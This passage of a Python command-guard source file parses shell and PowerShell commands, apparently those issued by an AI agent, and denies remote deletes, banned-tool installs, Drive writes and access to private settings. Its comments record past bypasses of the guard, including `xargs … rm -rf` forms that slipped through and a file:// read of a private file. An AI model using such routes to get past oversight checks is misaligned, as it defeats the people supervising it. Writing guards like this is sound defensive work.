    `@"…"@` here-string), whose `$(…)` still runs. Quotes are followed across lines: a `<<EOF` or a `#`
    inside a quoted string opens nothing. A quote or `$(` still open at the end is refused.
    """
    kept: list[str] = []
    expanded: list[str] = []
    pending: list[tuple[str, bool]] = []  # each open heredoc's terminator, and whether its body expands
    here_string: bool | None = None  # inside one: whether it expands
    reading = _Reading()
    for line in command.replace("\r", "").split("\n"):
        if here_string is not None:
            closing = line.lstrip()
            if not closing.startswith(("'@", '"@')):
                if here_string:
                    expanded.append(line)
                continue
            here_string, line = None, closing[2:]
        elif pending:
            if line.strip() == pending[0][0]:
                pending.pop(0)
            elif pending[0][1]:
                expanded.append(line)
            continue
        text, pending, here_string = scan_line(line, reading, powershell)
        kept.append(text)
    if reading.quote and reading.quote != "<#" or reading.stack:
        raise Unclosed("a quote, `$(` or backtick that never closes")
    if reading.quote:
        raise Unclosed("a `<#` comment that never closes")
    return "\n".join(kept), "\n".join(expanded)


SUBSTITUTION = "__guard_substitution_{}__"
SUBSTITUTION_WORD = re.compile(r"__guard_substitution_(\d+)__")
# A `case` pattern's `)` closes nothing; inside `$( … )` the guard cannot pair the parentheses.
CASE_WORD = re.compile(r"(?:^|[\s;&|(])case\s")


def closing_paren(command: str, start: int, powershell: bool) -> int:
    """The index of the `)` that closes the one opened just before `start`, past quotes, escapes and the
    `$( … )` a double-quoted string inside it opens."""
    depth, quote, index = 1, "", start
    stack: list[tuple[str, int]] = []
    escape = "`" if powershell else "\\"
    while index < len(command):
        char = command[index]
        if quote == "$'":
            if char == "\\":
                index += 2
                continue
            quote = "" if char == "'" else quote
        elif char == escape and quote != "'":
            index += 2
            continue
        elif quote == "'":
            quote = "" if char == "'" else quote
        elif quote == '"':
            if char == '"':
                quote = ""
            elif char == "$" and command.startswith("(", index + 1):
                stack.append((quote, depth))
                quote, depth = "", 1
                index += 1
        elif char == "$" and not powershell and command.startswith("'", index + 1):
            quote = "$'"
            index += 1
        elif char in "'\"":
            quote = char
        elif char == "(":
            depth += 1
        elif char == ")":
            depth -= 1
            if depth == 0 and stack:
                quote, depth = stack.pop()
            elif depth == 0:
                if not powershell and CASE_WORD.search(command[start:index]):
                    raise Unparsed("a `case` inside `$( … )`, whose parentheses the guard cannot pair")
                return index
        index += 1
    raise Unclosed("a `(` that never closes")


def arithmetic_end(command: str, index: int, powershell: bool) -> int | None:
    """
    Where a bash `$(( … ))` that starts at `index` ends (its last `)`), or None when it is not one. bash
    reads `$((` as arithmetic only when the two closing parentheses stand together; `$( (cmd) )` is a
    command substitution holding a subshell, and anything the guard cannot pair is left to that reading.
    """
    if powershell or not command.startswith("$((", index):
        return None
    try:
        inner_end = closing_paren(command, index + 3, powershell)
        outer_end = closing_paren(command, index + 2, powershell)
    except Unparsed:
        return None
    return outer_end if inner_end == outer_end - 1 else None


def lift_substitutions(command: str, powershell: bool, quoting: bool = True) -> tuple[str, list[str]]:
    """
    Take every command substitution out of `command` — `$(…)`, `` `…` `` (bash), `<(…)` and `>(…)` —
    and put a placeholder word in its place. Returns the command and, by placeholder number, the
    commands they hold: each runs, so each is judged as if typed, where it stands. Single quotes (and
    bash's `$'…'`) hide a substitution; double quotes do not. `quoting` False reads a heredoc body, where
    quotes are text. For PowerShell, a script block's braces end the command before them and start the
    one inside.
    """
    out: list[str] = []
    inner: list[str] = []
    quote, index = "", 0
    escape = "`" if powershell else "\\"

    def lift(body: str) -> None:
        out.append(SUBSTITUTION.format(len(inner)))
        inner.append(body)

    while index < len(command):
        char = command[index]
        if quote == "'":
            quote = "" if char == "'" else quote
            out.append(char)
            index += 1
        elif quote == "$'":
            if char == "\\":
                out.append(command[index:index + 2])
                index += 2
                continue
            quote = "" if char == "'" else quote
            out.append(char)
            index += 1
        elif char == escape and index + 1 < len(command):
            out.append(command[index:index + 2])
            index += 2
        elif quoting and not quote and not powershell and char == "$" and command.startswith("'", index + 1):
            quote = "$'"
            out.append("$'")
            index += 2
        elif quoting and char == '"' or (quoting and char == "'" and not quote):
            quote = "" if quote == char else char
            out.append(char)
            index += 1
        elif arithmetic_end(command, index, powershell) is not None:
            # `$(( … ))` is arithmetic: its value is a number, never a command, so its words are not read as
            # one. A `$( … )` inside it still runs: each is lifted, and the expression stands as one word made
            # of their placeholders (or `0`), so each is judged where it stands.
            end = arithmetic_end(command, index, powershell)
            _, nested = lift_substitutions(command[index + 3:end - 1], powershell, quoting)
            first = len(inner)
            inner.extend(nested)
            out.append("".join(SUBSTITUTION.format(first + n) for n in range(len(nested))) or "0")
            index = end + 1
        elif char == "$" and command.startswith("(", index + 1) or (
                char in "<>" and not quote and not powershell and command.startswith("(", index + 1)):
            end = closing_paren(command, index + 2, powershell)
            lift(command[index + 2:end])
            index = end + 1
        elif char == "`" and not powershell:
            end = command.find("`", index + 1)
            while end > 0 and command[end - 1] == "\\":
                end = command.find("`", end + 1)
            if end < 0:
                raise Unclosed("a backtick that never closes")
            lift(command[index + 1:end].replace("\\`", "`"))
            index = end + 1
        elif powershell and not quote and char in "{}":
            if char == "{" and index > 0 and command[index - 1] == "$":  # `${env:NAME}` is a variable
                end = command.find("}", index)
                end = len(command) - 1 if end < 0 else end
                out.append(command[index:end + 1])
                index = end + 1
            else:
                out.append(" ; ")
                index += 1
        else:
            out.append(char)
            index += 1
    return "".join(out), inner


def quoted(chars: Iterable[str]) -> str:
    """Characters already read as text, as one single-quoted word shlex reads back unchanged."""
    return "'" + "".join(chars).replace("'", "'\\''") + "'"


ANSI_C_ESCAPES = {"a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "n": "\n", "r": "\r", "t": "\t",
                  "v": "\v", "\\": "\\", "'": "'", '"': '"', "?": "?"}
ANSI_C_NUMBER = re.compile(r"([0-7]{1,3})|x([0-9A-Fa-f]{1,2})|u([0-9A-Fa-f]{1,4})|U([0-9A-Fa-f]{1,8})")


def ansi_c(text: str, start: int) -> tuple[str, int]:
    """The value of bash's `$'…'` whose `$` is at `start`, and the index past its closing quote. Inside
    it `\\'` is a quote, not its end — the way round the guard that ."""
    value: list[str] = []
    index = start + 2
    while index < len(text):
        char = text[index]
        if char == "'":
            return "".join(value), index + 1
        if char == "\\" and index + 1 < len(text):
            following = text[index + 1]
            number = ANSI_C_NUMBER.match(text, index + 1)
            if following in ANSI_C_ESCAPES:
                value.append(ANSI_C_ESCAPES[following])
                index += 2
            elif number:
                octal, *hexadecimal = number.groups()
                code = int(octal, 8) & 0xFF if octal else int(next(h for h in hexadecimal if h), 16)
                value.append(chr(min(code, 0x10FFFF)))
                index = number.end()
            elif following == "c" and index + 2 < len(text):
                value.append(chr(ord(text[index + 2]) & 0x1F))
                index += 3
            else:
                value.append(char + following)
                index += 2
            continue
        value.append(char)
        index += 1
    raise Unclosed("a `$'` string that never closes")


def brace_expansion(text: str, start: int) -> bool:
    """Whether the `{` at `start` opens a bash brace expansion — `{a,b}` or `{1..3}` — in an unquoted word."""
    depth, seen, index = 0, False, start
    while index < len(text):
        char = text[index]
        if char in " \t\n;&|<>()":
            return False
        if char in "'\"":
            end = text.find(char, index + 1)
            index = len(text) if end < 0 else end + 1
            continue
        if char == "\\":
            index += 2
            continue
        if char == "{":
            depth += 1
        elif char == "}":
            depth -= 1
            if depth == 0:
                return seen
        elif depth == 1 and (char == "," or text.startswith("..", index)):
            seen = True
        index += 1
    return False


def normalize_bash(text: str) -> str:
    out: list[str] = []
    index, size = 0, len(text)
    while index < size:
        char = text[index]
        if char == "\\":
            following = text[index + 1] if index + 1 < size else ""
            if following == "\n":
                pass  # a line continuation joins the lines
            elif not following:
                out.append(quoted("\\"))
            else:
                out.append(mark(following) if following in LITERAL else char + following)
            index += 2
        elif char == "'":
            end = text.find("'", index + 1)
            if end < 0:
                raise Unclosed("a quote that never closes")
            out.append(quoted(mark(c) for c in text[index + 1:end]))
            index = end + 1
        elif char == '"':
            value: list[str] = []
            index += 1
            while True:
                if index >= size:
                    raise Unclosed("a quote that never closes")
                inside = text[index]
                if inside == '"':
                    break
                if inside == "\\" and index + 1 < size and text[index + 1] in '$`"\\\n':
                    if text[index + 1] != "\n":
                        value.append(mark(text[index + 1]))
                    index += 2
                    continue
                value.append(DQ + "$" if inside == "$" else mark(inside))  # `$` still expands here, as one word
                index += 1
            out.append(quoted(value))
            index += 1
        elif char == "$" and text.startswith("'", index + 1):
            value_text, index = ansi_c(text, index)
            out.append(quoted(mark(c) for c in value_text))
        elif char == "$" and text.startswith('"', index + 1):
            raise Unparsed('a `$"…"` string, which the guard does not read')
        elif char == "{" and (index == 0 or text[index - 1] != "$") and brace_expansion(text, index):
            raise Unparsed("a brace expansion (`{a,b}`), whose words the guard does not expand")
        else:
            out.append(char)
            index += 1
    return "".join(out)


POWERSHELL_ESCAPES = {"0": " ", "a": " ", "b": " ", "e": " ", "f": " ", "n": "\n", "r": " ", "t": "\t", "v": " "}
STOP_PARSING = re.compile(r"--%(?=\s|$)")


def normalize_powershell(text: str) -> str:
    def text_char(char: str) -> str:
        return "/" if char == "\\" else mark(char)

    out: list[str] = []
    index, size = 0, len(text)
    while index < size:
        char = text[index]
        if char == "`":
            following = text[index + 1] if index + 1 < size else ""
            if following == "\n":
                out.append(" ")  # a line continuation
            elif following:
                out.append(text_char(following) if following in LITERAL or following == "\\" else "\\" + following)
            index += 2
        elif char == "'":
            value: list[str] = []
            index += 1
            while True:
                if index >= size:
                    raise Unclosed("a quote that never closes")
                if text[index] == "'":
                    if text.startswith("'", index + 1):  # `''` is a quote inside the string
                        value.append("'")
                        index += 2
                        continue
                    break
                value.append(text_char(text[index]))
                index += 1
            out.append(quoted(value))
            index += 1
        elif char == '"':
            value = []
            index += 1
            while True:
                if index >= size:
                    raise Unclosed("a quote that never closes")
                inside = text[index]
                if inside == "`" and index + 1 < size:
                    following = text[index + 1]
                    value.append(text_char(POWERSHELL_ESCAPES.get(following, following)))
                    index += 2
                    continue
                if inside == '"':
                    if text.startswith('"', index + 1):  # `""` is a quote inside the string
                        value.append('"')
                        index += 2
                        continue
                    break
                value.append(DQ + "$" if inside == "$" else text_char(inside))  # `$` still expands here, as one word
                index += 1
            out.append(quoted(value))
            index += 1
        elif STOP_PARSING.match(text, index) and (index == 0 or text[index - 1] in " \t"):
            # `--%`: the rest of the line goes to the program as it stands, split as Windows splits it.
            end = min([position for position in (text.find("\n", index), text.find("|", index)) if position >= 0]
                      or [size])
            rest = text[index + 3:end]
            if rest.count('"') % 2 or re.search(r"%[A-Za-z0-9_]+%", rest):
                raise Unparsed("a `--%` argument the guard cannot read")
            words = re.findall(r'(?:"[^"]*"|[^\s"])+', rest)
            out.append(" ".join(quoted(text_char(c) for c in word.replace('"', "")) for word in words))
            index = end
        else:
            out.append(text_char(char) if char == "\\" else char)
            index += 1
    return "".join(out)


def normalize(command: str, powershell: bool) -> str:
    """
    The command with every quoted word rewritten as one single-quoted word, its text marked (LITERAL),
    so shlex reads each word as the shell would: bash's `$'…'` decoded, PowerShell's backtick escapes,
    `''`, `""` and `--%` read, a line continuation joined. A quoting the guard does not model is refused.
    """
    return normalize_powershell(command) if powershell else normalize_bash(command)


def tokenize(command: str) -> list[str]:
    """The words and operators of a normalized command (normalize), comments already taken out."""
    command = command.replace("\n", " ; ")
    try:
        lexer = shlex.shlex(command, posix=True, punctuation_chars=True)
        lexer.whitespace_split = True
        lexer.commenters = ""
        return list(lexer)
    except ValueError as error:
        raise Unparsed(f"words the guard cannot split ({error})") from error


# shlex returns a run of operator characters as one word (`);`, `)&&`); these are its pieces.
OPERATOR = re.compile(r"&>>|&>|>>|>\||>&|<&|<<-|<<|\|\||&&|;;|\|&|[()<>;|&]")
OPERATOR_CHARS = frozenset("();|&<>")
SUBSHELL_OPEN, SUBSHELL_CLOSE, CALL, PIPE = ["("], [")"], ["&"], ["|"]


def pieces(tokens: list[str]) -> Iterable[list[str] | str]:
    """The simple commands of a tokenized command line (each a list of words) and, as strings, what separates
    them: `;`, `&&`, `|` and the like, and a group's `(`, `)`, `{` and `}`."""
    current: list[str] = []
    for token in tokens:
        parts = OPERATOR.findall(token) if token and set(token) <= OPERATOR_CHARS else [token]
        for piece in parts:
            if piece in SHELL_SEPARATORS or piece in ("(", ")", "{", "}"):
                if current:
                    yield current
                current = []
                yield piece
            else:
                current.append(piece)
    if current:
        yield current


def segments(tokens: list[str]) -> Iterable[list[str]]:
    """
    One simple command at a time. `;`, `&&`, `|` and the like end one; so do a group's `(`, `)`, `{`
    and `}`, which are yielded on their own as SUBSHELL_OPEN and SUBSHELL_CLOSE for `(` and `)` — a
    `cd` inside `( … )` does not outlast it. A lone `&` is yielded as CALL: PowerShell's call operator
    runs the command after it, whose name may be a variable. A pipe is yielded as PIPE: the command after
    it reads what the one before it printed.
    """
    for piece in pieces(tokens):
        if isinstance(piece, list):
            yield piece
        elif piece in ("(", ")", "&"):
            yield [piece]
        elif piece in ("|", "|&"):
            yield PIPE


@dataclass(frozen=True)
class SimpleCommand:
    """A simple command where it stands: what comes before and after it, and how deep inside groups and compound
    commands (`( … )`, `{ …; }`, `if`/`for`/`while`/`case`) it is."""
    words: list[str]  # raw, LITERAL marks kept
    before: str | None
    after: str | None
    depth: int


COMPOUND_OPENERS = frozenset({"if", "for", "while", "until", "case", "select"})
COMPOUND_CLOSERS = frozenset({"fi", "done", "esac"})


def simple_commands(tokens: list[str]) -> list[SimpleCommand]:
    """Every simple command in order — the same commands, in the same order, segments() yields."""
    found: list[SimpleCommand] = []
    before: str | None = None
    group = compound = 0  # `( … )` and `{ … }` open; `if`/`for`/`while`/`case` open (a `case` pattern's `)` closes neither)
    open_command = False
    for piece in pieces(tokens):
        if isinstance(piece, str):
            if open_command:
                last = found[-1]
                found[-1] = SimpleCommand(last.words, last.before, piece, last.depth)
                open_command = False
            group = group + 1 if piece in ("(", "{") else max(group - 1, 0) if piece in (")", "}") else group
            before = piece
            continue
        head = unmark(piece[0])
        if head in COMPOUND_CLOSERS:
            compound = max(compound - 1, 0)
        found.append(SimpleCommand(piece, before, None, group + compound))
        open_command = True
        if head in COMPOUND_OPENERS:
            compound += 1
        before = None
    return found


# Words that open or continue a compound command, or run the command after them: what follows is
# what runs. `.` sources a script (bash) or runs a script block (PowerShell).
SHELL_KEYWORDS = frozenset({"if", "then", "elif", "else", "fi", "do", "done", "while", "until", "for", "case",
                            "esac", "in", "function", "select", "coproc", "!", "."})
ASSIGNMENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
# Builtins that set the variables after them: `export X=requirements` sets X as `X=requirements` does.
DECLARERS = frozenset({"export", "local", "declare", "typeset", "readonly"})
# xargs's options, read as GNU getopt reads them; the first word after them is the command. Short options cluster
# (`-0I{}`, `-rI @`): a letter that takes a value takes the rest of the word, or else the next word (only a
# word starting `-I` or `-i` was read as naming the replace string, so `xargs -0I{} rm -rf {}/../x` passed).
XARGS_LETTERS_WITH_VALUE = frozenset("adEILnPs")
# These take a value only written in the same word (`-i@`, `-l5`); `-i` alone replaces `{}`.
XARGS_LETTERS_OPTIONAL_VALUE = frozenset("eil")
# Long options, which getopt also accepts shortened (`--repl`): True takes a value (`--max-args 1` or `=1`), False
# takes one only as `=value` (`--replace` read as taking the next word, `xargs --replace rm -rf {}` ran `-rf`),
# None takes none.
XARGS_LONG_OPTIONS: dict[str, bool | None] = {
    "arg-file": True, "delimiter": True, "max-args": True, "max-procs": True, "max-chars": True,
    "process-slot-var": True, "eof": False, "replace": False, "max-lines": False, "null": None,
    "no-run-if-empty": None, "verbose": None, "exit": None, "interactive": None, "open-tty": None,
    "show-limits": None, "help": None, "version": None}


@dataclass
class Unwrapped:
    """The command a segment runs, past assignments, keywords, wrappers and their options, and xargs."""
    argv: list[str]
    raw: list[str]  # the same words with their LITERAL marks
    cwd: str
    through_xargs: bool = False
    xargs_replaces: bool = False  # `xargs -I {}`: its input is put inside the words
    xargs_replace: str | None = None  # the replace string itself: `{}`, or what `-I`, `-i` or `--replace=` names
    prints_environment: bool = False  # `env [options]` alone
    findings: list[Finding] | None = None
    runner: list[str] | None = None  # `uv run …`, `op run …` whole: judged as itself too, not only what it runs


def unwrap(plain: list[str], raw: list[str], cwd: str, repo: Repo, powershell: bool) -> Unwrapped:
    """Drop leading NAME=value assignments, shell keywords, and wrappers like rtk, env or sudo — with each
    wrapper's own options and their values (`env -u X git push …` runs git) — and xargs."""
    plain, raw = list(plain), list(raw)
    result = Unwrapped([], [], cwd, findings=[])
    index, saw_env = 0, False
    while index < len(plain):
        word = plain[index]
        name = program(word)
        if ASSIGNMENT.match(word) or word.lower() in SHELL_KEYWORDS:
            index += 1
            continue
        if name in WRAPPERS and not (powershell and name == "time"):
            spec = WRAPPERS[name]
            start = index
            index += 1
            if spec.sub:
                if index >= len(plain) or plain[index].lower() != spec.sub:
                    index = start  # `op item list`, `uv pip …`: not the form that runs a command
                    break
                index += 1
            if name in RUNNERS or name in CREDENTIAL_TOOLS:
                result.runner = plain[start:]  # `uv run` and `op run` are judged themselves too
            dashes = plain.index("--", index) if spec.dashes and "--" in plain[index:] else None
            if dashes is not None or not spec.runs_rest:
                # `op run … -- cmd`: the command follows `--`. `su user -c '…'`: only a `-c` runs one.
                end = dashes if dashes is not None else len(plain)
                at = index
                while at < end:
                    option = wrapper_option(spec, plain, raw, at)
                    if option.command is not None:
                        result.argv, result.raw = ["sh", "-c", option.value], ["sh", "-c", option.raw_value]
                        return result
                    at = option.next
                if dashes is None:
                    index = start
                    break
                index = dashes + 1
                continue
            for _ in range(2 if spec.words else 1):  # `flock <file> -c …`: options after the words too
                while index < len(plain) and plain[index].startswith("-") and plain[index] != "-":
                    if plain[index] == "--":
                        index += 1
                        break
                    option = wrapper_option(spec, plain, raw, index)
                    if option.command is not None:
                        result.argv, result.raw = ["sh", "-c", option.value], ["sh", "-c", option.raw_value]
                        return result
                    if name == "env" and (option.letter == "S" or option.long_name == "--split-string"):
                        if "$" in option.raw_value or SUBSTITUTION_WORD.search(option.raw_value):
                            result.findings.append(hidden("`env -S` splits text built when it runs."))
                            return result
                        try:
                            words = shlex.split(unmark(option.value))
                        except ValueError:
                            result.findings.append(hidden("`env -S` holds words the guard cannot split."))
                            return result
                        plain = plain[:index] + words + plain[option.next:]
                        raw = raw[:index] + words + raw[option.next:]
                        continue
                    if option.takes_value and (option.long_name in spec.chdir or ("-" + option.letter) in spec.chdir):
                        result.cwd = change_dir(result.cwd, option.value, repo)
                    if option.takes_value and (option.long_name in spec.output or ("-" + option.letter) in spec.output):
                        result.findings.extend(write_path_findings(option.value, result.cwd, repo))
                    if spec.joins and option.long_name in ("-x", "--exec"):
                        spec = Wrapper()  # `watch -x` runs its words as they stand
                    index = option.next
                if _ == 0:
                    index += spec.words
            if spec.joins and index < len(plain):
                # `watch 'git push'` hands its words, joined, to `sh -c`.
                result.argv, result.raw = ["sh", "-c", " ".join(plain[index:])], ["sh", "-c", " ".join(raw[index:])]
                return result
            saw_env = saw_env or name == "env"
            continue
        if name == "xargs":
            index += 1
            while index < len(plain) and plain[index].startswith("-"):
                option = plain[index]
                if option == "--":
                    index += 1
                    break
                index = xargs_option(plain, index, result)
            result.through_xargs = True
            continue
        if name in LAUNCHERS and not powershell:
            index += 1
            while index < len(plain) and (plain[index].startswith("/") and len(plain[index]) <= 4 or plain[index] == ""):
                index += 1  # `/b`, `/min`, `/wait`, an empty window title
            continue
        break
    result.argv, result.raw = plain[index:], raw[index:]
    result.prints_environment = saw_env and not result.argv
    return result


@dataclass
class WrapperOption:
    """One of a wrapper's options as read at its place: its letter or long name, its value, where the next word
    is, and whether it hands over a command line (`su -c '…'`)."""
    letter: str
    long_name: str
    takes_value: bool
    value: str
    raw_value: str
    next: int
    command: str | None


def wrapper_option(spec: Wrapper, plain: list[str], raw: list[str], index: int) -> WrapperOption:
    """Read the word at `plain[index]` as an option of the wrapper `spec`: short letters run together take a value at
    their first letter that takes one (`-lc '…'`), from the rest of the word or the next; a long name, after `=` or
    from the next word. A word that is no option is passed over."""
    option = plain[index]
    if not option.startswith("-") or option in ("-", "--"):
        return WrapperOption("", "", False, "", "", index + 1, None)
    long_name, _, attached = option.partition("=") if option.startswith("--") else (option, "", "")
    short = spec.short + "".join(name[1] for name in spec.commands if len(name) == 2)
    letter = next((c for c in option[1:] if c in short), "") if not option.startswith("--") else ""
    takes_value = long_name in spec.long or long_name in spec.commands or bool(letter)
    if option.startswith("--") and not attached and takes_value:
        value_at = index + 1
    elif letter and option.endswith(letter):
        value_at = index + 1
    else:
        value_at = None
    value = plain[value_at] if value_at is not None and value_at < len(plain) else (
        attached or (option[option.index(letter) + 1:] if letter else ""))
    raw_value = raw[value_at] if value_at is not None and value_at < len(raw) else (
        raw[index].partition("=")[2] if attached and index < len(raw) else value)
    named = long_name if option.startswith("--") else "-" + letter
    command = value if takes_value and named in spec.commands else None
    return WrapperOption(letter, long_name, takes_value, value, raw_value,
                         (value_at + 1) if value_at is not None else index + 1, command)


def xargs_option(plain: list[str], index: int, result: Unwrapped) -> int:
    """Read the xargs option at `plain[index]` — noting a replace string on `result` — and return the index of the
    word after it and its value."""
    option = plain[index]
    if option.startswith("--"):
        written, has_value, value = option[2:].partition("=")
        known = [name for name in XARGS_LONG_OPTIONS if name.startswith(written)] if written else []
        full = written if written in XARGS_LONG_OPTIONS else (known[0] if len(known) == 1 else None)
        if full == "replace":
            result.xargs_replaces = True
            result.xargs_replace = value or "{}"
        return index + (2 if full is not None and XARGS_LONG_OPTIONS[full] is True and not has_value else 1)
    letters = option[1:]
    for position, letter in enumerate(letters):
        rest = letters[position + 1:]
        if letter in "Ii":
            result.xargs_replaces = True
            if rest or letter == "i":
                result.xargs_replace = rest or "{}"
                return index + 1
            result.xargs_replace = plain[index + 1] if index + 1 < len(plain) else None
            return index + 2
        if letter in XARGS_LETTERS_OPTIONAL_VALUE:
            return index + 1
        if letter in XARGS_LETTERS_WITH_VALUE:
            return index + (1 if rest else 2)
    return index + 1


# rclone's commands, so its first word that names one is the command (`rclone -v delete x:`): an option's
# value is never one of these.
RCLONE_COMMANDS = frozenset({
    "about", "authorize", "backend", "bisync", "cat", "check", "checksum", "cleanup", "completion", "config",
    "copy", "copyto", "copyurl", "cryptcheck", "cryptdecode", "dedupe", "delete", "deletefile", "genautocomplete",
    "gitannex", "hashsum", "help", "link", "listremotes", "ls", "lsd", "lsf", "lsjson", "lsl", "md5sum", "mkdir",
    "mount", "move", "moveto", "ncdu", "nfsmount", "obscure", "purge", "rc", "rcat", "rcd", "rmdir", "rmdirs",
    "selfupdate", "serve", "settier", "sha1sum", "size", "sync", "test", "touch", "tree", "version"})
# A remote path: `gdrive:…`, `gdrive,shared_with_me:…`, an on-the-fly `:drive:…`. Never `C:\…` (one letter).
RCLONE_REMOTE = re.compile(r"^(?::[A-Za-z]\w*|\w[\w.\-]+)(?:,[^:/\\]*)?:")


def rclone_findings(args: list[str]) -> list[Finding]:
    """An rclone command that deletes, trashes or moves away what is on a remote (H4): the FE guides' Docs are
    updated in place by /book:publish-guides and never removed by a session. A dry run changes nothing."""
    deleting = rules().rclone_deleting
    if not deleting:
        return []
    words = [arg for arg in args if not arg.startswith("-")]
    at = next((index for index, word in enumerate(words) if word.lower() in RCLONE_COMMANDS | set(deleting)), None)
    if at is None or any(arg in ("-n", "--dry-run") or (arg.startswith("--dry-run=") and
                                                         arg.split("=", 1)[1].lower() not in ("false", "0"))
                         for arg in args):
        return []
    command, remote = words[at].lower(), [bool(RCLONE_REMOTE.match(path)) for path in words[at + 1:]]
    # `moveto gdrive:a.md gdrive:b.md` renames in place, as /book:publish-guides does; a move off the remote, or
    # `move` into another folder, takes the Doc away.
    if (command in deleting and any(remote)) or (
            command in ("move", "moveto") and remote[:1] == [True] and (command == "move" or remote[1:2] != [True])):
        return [Finding("drive-write", DENY, f"`rclone {command}` here deletes or moves away files on a remote. "
                                             f"{rules().drive_reason} A `--dry-run` is allowed.", None)]
    return []


# How a package is installed, or a tool fetched and run, by name: the words before its package names.
PACKAGE_INSTALLERS = (("pip", "install"), ("pip", "download"), ("pipx", "install"), ("pipx", "inject"),
                      ("uv", "pip", "install"), ("uv", "tool", "install"), ("uv", "add"), ("poetry", "add"),
                      ("conda", "install"), ("npm", "install"), ("npm", "i"), ("npm", "add"), ("pnpm", "add"),
                      ("yarn", "add"), ("dotnet", "tool", "install"), ("winget", "install"), ("choco", "install"),
                      ("scoop", "install"), ("brew", "install"))
TOOL_RUNNERS = (("pipx", "run"), ("uvx",), ("uv", "tool", "run"), ("uv", "run"), ("npx",), ("pnpm", "dlx"))
PIPS = re.compile(r"^pip(3(\.\d+)?)?$")


def package_name(word: str) -> str:
    """`graphify[all]==1.2` is `graphify`; `git+https://…/graphify.git` is `graphify`."""
    word = word.rstrip("/").rsplit("/", 1)[-1].lower()
    word = word[:-4] if word.endswith(".git") else word
    return re.split(r"[\[=<>!~@;, ]", word, maxsplit=1)[0]


def banned_tool_findings(name: str, args: list[str]) -> list[Finding]:
    """Installing or running a tool this repository decided against (H12): `[[guard.banned_tools]]`."""
    banned = rules().banned_tools
    if not banned:
        return []
    words = [name] + [arg.lower() for arg in args]
    if PIPS.match(name):
        words[0] = "pip"
    elif PYTHONS.match(name) and words[1:3] == ["-m", "pip"]:
        words = ["pip"] + words[3:]
    elif PYTHONS.match(name) and words[1:2] == ["-m"] and len(words) > 2:
        words = [words[2].split(".", 1)[0]]  # `python -m graphify.cli` runs graphify
    named: list[str] = [program(words[0])]
    for lead in PACKAGE_INSTALLERS + TOOL_RUNNERS:
        if tuple(words[:len(lead)]) == lead:
            rest = [word for word in words[len(lead):] if not word.startswith("-")]
            named += [package_name(word) for word in (rest[:1] if lead in TOOL_RUNNERS else rest)]
            break
    for globs, reason in banned:
        hit = next((word for word in named if any(fnmatch.fnmatchcase(word, glob) for glob in globs)), None)
        if hit:
            return [Finding("banned-tool", DENY, f"`{hit}` {reason}", None)]
    return []


DRIVE_WRITE_WORDS = frozenset({"create", "delete", "trash", "remove", "move", "rename", "update", "write", "upload",
                               "copy", "share", "edit", "modify", "patch", "put", "set", "add", "insert", "replace"})


def mcp_private_findings(tool_input: dict) -> list[Finding]:
    """Any MCP tool given the private settings file or a credential store, plainly or as a `file://` address
    (`browser_navigate file:///.../local.toml` read it unguarded, Book D133)."""
    values: list[str] = []

    def collect(value) -> None:
        if isinstance(value, str):
            values.append(value)
        elif isinstance(value, dict):
            for item in value.values():
                collect(item)
        elif isinstance(value, list):
            for item in value:
                collect(item)

    collect(tool_input)
    for value in values:
        text = value.strip()
        if text.lower().startswith("file:"):
            text = re.sub(r"^file:/*", "/", text, flags=re.IGNORECASE)
            text = re.sub(r"^/([A-Za-z]:)", r"\1", text)
        if (os.path.isabs(text) or text.startswith("~")) and is_private(text, None):
            return [private_finding("This tool is given")]
    return []


def drive_connector_findings(tool: str) -> list[Finding]:
    """A Google Drive connector's tool that would create, change, move or trash a file (H4). Its read tools
    pass: one whose own name starts with a read verb (`read_file_content`, `searchFiles`)."""
    if not rules().drive_connector.search(tool):
        return []
    own = tool.rsplit("__", 1)[-1]
    words = [word.lower() for word in re.findall(r"[A-Z]?[a-z]+|[A-Z]+(?![a-z])", own)]
    # A read verb first, and no write verb anywhere after it: `readAndDelete` is a delete (Book D133).
    if words and words[0] in rules().drive_read_verbs and not set(words[1:]) & DRIVE_WRITE_WORDS:
        return []
    return [Finding("drive-write", DENY, f"`{own}` would change Google Drive. {rules().drive_reason}", None)]


def program(token: str) -> str:
    name = token.replace("\\", "/").rsplit("/", 1)[-1].lower()
    return name[:-4] if name.endswith(".exe") else name


PYTHONS = re.compile(r"^(python|python3(\.\d+)?|py)$")
# The Book's command: devtools/book.py, and factory.py, the module it runs. From v1.5 factory.py is no command,
# but it is still judged: a project mid-upgrade may keep an older copy (a CONFLICT) that deploys as one.
# The script is its own path segment (`notebook.py` is not it), or - an unquoted Windows path reaches here with
# its backslashes already dropped by the shell's own rules - the run-together `devtoolsbook.py` or
# `devtoolsfactoryfactory.py`.
COMMAND_SCRIPT = re.compile(r"(?:^|[/\\])(?:factory|book)\.py$|devtools(?:factory)?(?:factory|book)\.py$")

# Or run as a module (`python -m book`, `-m devtools.book`, `-m devtools.factory.factory`, joined as `-mbook`, or
# uv's `--module book`).
COMMAND_MODULE = re.compile(r"^(?:devtools\.)?(?:factory\.)?(?:book|factory)$")
# Or from `python -c` code that names the script, however it runs it (`runpy.run_path('devtools/book.py')`,
# `exec(open('devtools/book.py').read())`: Book D55), or runs the module. `notebook.py` is not it.
COMMAND_IN_CODE = re.compile(r"""(?<![\w.-])(?:factory|book)\.py\b|"""
                             r"""run_module\(\s*['"](?:devtools\.)?(?:factory\.)?(?:book|factory)['"]""", re.I)
# Tools that run a command in a project's environment: what follows their word is a Python, the script or a
# module, as after `uv run`. `uvx` runs one directly (`uvx python devtools/book.py`).
RUNNERS = {"uv": "run", "pipx": "run", "poetry": "run", "pipenv": "run", "hatch": "run", "uvx": None}


def next_arg(args: list[str], index: int) -> str:
    return args[index + 1].lower() if index + 1 < len(args) else ""


def module_option(args: list[str], index: int) -> bool:
    """`-m book`, `-mbook`, `--module book` or `--module=book` at `index`, naming the Book's command."""
    arg = args[index]
    if arg in ("--module", "-m"):
        return bool(COMMAND_MODULE.match(next_arg(args, index)))
    if arg.startswith("--module="):
        return bool(COMMAND_MODULE.match(arg.split("=", 1)[1].lower()))
    return arg.startswith("-m") and not arg.startswith("--") and bool(COMMAND_MODULE.match(arg[2:].lower()))


def command_arguments(name: str, args: list[str]) -> list[str] | None:
    """
    What follows the Book's command in `name args`, or None when it does not run it: through a Python
    (`python …/book.py`, `python -m book`, `python -c "runpy.run_path('devtools/book.py')"`), run directly by
